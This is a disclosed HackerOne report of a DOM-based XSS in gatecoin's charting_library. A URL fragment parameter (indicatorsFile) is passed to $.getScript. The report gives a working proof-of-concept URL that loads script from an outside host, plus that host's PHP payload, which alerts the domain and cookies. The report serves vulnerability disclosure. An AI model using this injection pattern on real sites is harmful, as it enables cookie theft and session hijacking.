---
title: "DOM Based XSS charting_library"
type: raw-vuln-report
source: hackerone
program: gatecoin
platform_id: "351275"
url: https://hackerone.com/reports/351275
severity: medium
state: closed
published: 2018-10-19
submitted: 2018-05-14
fetched_at: 2026-11-04
immutable: true
---

# DOM Based XSS charting_library

## Report Details
- **Report ID**: 351275
- **URL**: https://hackerone.com/reports/351275
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2018-05-14T07:47:27.514Z
- **Disclosed**: 2018-10-19T07:53:26.464Z

## Reporter
- **Username**: bobrov
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: gatecoin

## Vulnerability Information
**Description**
charting_library contains a DOM Based XSS vulnerability that allows to load an external JS script and execute it.

**PoC**
Open URL in any browser
```
https://gatecoin.com/widget-trade/assets/charting_library/static/tv-chart.html#indicatorsFile=//blackfan.ru/tv-chart-poc&disabledFeatures=[]&enabledFeatures=[]
```

**Vulnerable script**
https://gatecoin.com/widget-trade/assets/charting_library/static/bundles/library.js

**Vulnerable code**
```js
$.getScript(urlParams.indicatorsFile)
```

blackfan.ru/tv-chart-poc source
```php
<?php
header("Access-Control-Allow-Origin: *");
header("Access-Control-Allow-Headers: cache-control, X-Requested-With");
?>
alert(document.domain); 
alert(document.cookie); 
```

## Impact

DOM Based XSS

## Attachments
No attachments
